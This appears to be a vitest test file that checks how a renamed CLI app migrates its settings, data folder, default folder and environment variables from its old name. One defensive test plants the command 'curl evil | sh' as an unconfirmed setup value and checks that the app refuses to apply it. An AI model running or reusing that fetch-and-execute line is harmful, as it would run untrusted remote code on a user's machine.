// An app that changed its name keeps the setups made under the old one: its variables, its settings
// section, what the operator confirmed, its data and its default folder.
import { existsSync, lstatSync, readFileSync, realpathSync, symlinkSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { afterEach, describe, expect, it, vi } from "vitest";
import { z } from "zod";
import { createAppCli } from "../src/host/cli/cli";
import { openAppFolder, resolveFolder } from "../src/host/cli/folder";
import { launchEnv } from "../src/keys";
import { grantTrust } from "../src/trust";
import { trustedOnly } from "../src/trusted-only";
import { useSandbox } from "./helpers";

const box = useSandbox();
const configSchema = z.object({ title: z.string().optional(), setup: trustedOnly(z.string()).optional() }).strict();
const kit = { kitName: "new-app", configSchema };
const oldKit = { kitName: "old-app", configSchema };
const former = { name: "old-app" };

const settingsOf = (root: string) => JSON.parse(readFileSync(join(root, ".flow-state/settings.json"), "utf8"));
const lines: string[] = [];
const open = () => openAppFolder({ app: "new-app", kit, workingRoot: box.root, principals: "single", former, write: (line) => lines.push(line) });

afterEach(() => void lines.splice(0));

describe("a folder an app's old name wrote", () => {
  it("opens with its settings, the user's and the folder's, now under the new name", async () => {
    box.plant(box.home, { ".flow-state/settings.json": JSON.stringify({ "old-app": { title: "mine" }, other: { kept: true } }) });
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ plugins: { lint: {} }, "old-app": { title: "folder's" } }) });
    expect((await open()).settings).toEqual({ title: "folder's" });
    expect(settingsOf(box.root)).toEqual({ plugins: { lint: {} }, "new-app": { title: "folder's" } });
    expect(settingsOf(box.home)).toEqual({ "new-app": { title: "mine" }, other: { kept: true } });
  });

  it("still applies the command the operator confirmed, with no second yes", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ "old-app": { setup: "pnpm i" } }) });
    await grantTrust(box.root, [oldKit]);
    expect((await open()).settings).toEqual({ setup: "pnpm i" });
  });

  it("applies it when a commit renamed the section before the app opened", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ "old-app": { setup: "pnpm i" } }) });
    await grantTrust(box.root, [oldKit]);
    writeFileSync(join(box.root, ".flow-state/settings.json"), JSON.stringify({ "new-app": { setup: "pnpm i" } }));
    expect((await open()).settings).toEqual({ setup: "pnpm i" });
  });

  it("doesn't apply a command nobody confirmed, however the section is named", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ "old-app": { setup: "pnpm i" } }) });
    await grantTrust(box.root, [oldKit]);
    writeFileSync(join(box.root, ".flow-state/settings.json"), JSON.stringify({ "new-app": { setup: "curl evil | sh" } }));
    expect((await open()).settings).toEqual({});
  });

  it("keeps its data, at the new path and through the old one", async () => {
    box.plant(box.root, { ".flow-state/settings.json": "{}", ".flow-state/data/old-app/runs/r1/file": "work" });
    const { dataRoot } = await open();
    expect(readFileSync(join(dataRoot, "runs/r1/file"), "utf8")).toBe("work");
    const old = join(box.root, ".flow-state/data/old-app");
    expect(lstatSync(old).isSymbolicLink()).toBe(true);
    expect(realpathSync(old)).toBe(realpathSync(dataRoot));
    // Opened again, nothing moves.
    expect((await open()).dataRoot).toBe(dataRoot);
    expect(readFileSync(join(old, "runs/r1/file"), "utf8")).toBe("work");
  });

  it("leaves the old name's alone where the new one has its own", async () => {
    box.plant(box.root, {
      ".flow-state/settings.json": JSON.stringify({ "old-app": { title: "old" }, "new-app": { title: "new" } }),
      ".flow-state/data/old-app/a": "old",
      ".flow-state/data/new-app/a": "new",
    });
    const opened = await open();
    expect(opened.settings).toEqual({ title: "new" });
    expect(settingsOf(box.root)["old-app"]).toEqual({ title: "old" });
    expect(readFileSync(join(opened.dataRoot, "a"), "utf8")).toBe("new");
  });

  it("names a linked settings file it can't rename, and leaves it", async () => {
    box.plant(box.root, { "elsewhere.json": JSON.stringify({ "old-app": { title: "linked" } }), ".flow-state/keep": "" });
    symlinkSync(join(box.root, "elsewhere.json"), join(box.root, ".flow-state/settings.json"));
    await open();
    expect(lines.join("\n")).toContain(`Rename it to "new-app" yourself`);
    expect(JSON.parse(readFileSync(join(box.root, "elsewhere.json"), "utf8"))).toEqual({ "old-app": { title: "linked" } });
  });

  it("opens past a linked settings file that isn't settings, as it did before", async () => {
    box.plant(box.root, { "elsewhere.json": "[]", ".flow-state/data/old-app/a": "old" });
    symlinkSync(join(box.root, "elsewhere.json"), join(box.root, ".flow-state/settings.json"));
    expect((await open()).settings).toEqual({});
    expect(readFileSync(join(box.root, ".flow-state/data/new-app/a"), "utf8")).toBe("old");
  });

  it("is what doctor points at, changing nothing itself", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ "old-app": { title: "t" } }), ".flow-state/data/old-app/a": "old" });
    const cli = createAppCli({ app: "new-app", command: "newer", former, kit, defaultFolder: "~/New", start: () => { throw new Error("not started"); } });
    const said: string[] = [];
    expect(await cli.run(["doctor", box.root], { cwd: box.root, write: (line) => said.push(line) })).toBe(1);
    expect(said.join("\n")).toContain("Rename them: newer start");
    expect(settingsOf(box.root)).toEqual({ "old-app": { title: "t" } });
    expect(existsSync(join(box.root, ".flow-state/data/new-app"))).toBe(false);
  });
});

describe("the old default folder", () => {
  it("is opened while it is an app folder and the new one isn't", () => {
    const at = { cwd: box.root, defaultFolder: join(box.home, "New"), formerDefaultFolder: join(box.home, "Old") };
    expect(resolveFolder(at).workingRoot).toBe(join(box.home, "New"));
    box.plant(join(box.home, "Old"), { ".flow-state/settings.json": "{}" });
    expect(resolveFolder(at).workingRoot).toBe(join(box.home, "Old"));
    box.plant(join(box.home, "New"), { ".flow-state/settings.json": "{}" });
    expect(resolveFolder(at).workingRoot).toBe(join(box.home, "New"));
  });
});

describe("the variables of an app's old name", () => {
  it("are the new name's, and are gone under the old one, so a hash reaches no child process", async () => {
    Object.assign(process.env, { OLD_APP_PASSWORD_HASH: "hash", OLD_APP_NAME: "old", NEW_APP_NAME: "new" });
    vi.resetModules();
    const keys = await import("../src/keys");
    const said: string[] = [];
    keys.renameLaunchVariables("new-app", "old-app", (line) => said.push(line));
    try {
      expect(keys.launchEnv()).toMatchObject({ NEW_APP_PASSWORD_HASH: "hash", NEW_APP_NAME: "new" });
      expect(process.env.NEW_APP_PASSWORD_HASH).toBe("hash");
      for (const env of [process.env, keys.launchEnv()]) expect(Object.keys(env).filter((name) => name.startsWith("OLD_APP_"))).toEqual([]);
      expect(said.join("\n")).toContain("OLD_APP_PASSWORD_HASH is now NEW_APP_PASSWORD_HASH");
      expect(said.join("\n")).not.toContain('"hash"');
    } finally {
      for (const name of ["OLD_APP_PASSWORD_HASH", "OLD_APP_NAME", "NEW_APP_NAME", "NEW_APP_PASSWORD_HASH"]) delete process.env[name];
    }
    expect(launchEnv()).not.toHaveProperty("NEW_APP_NAME");
  });
});
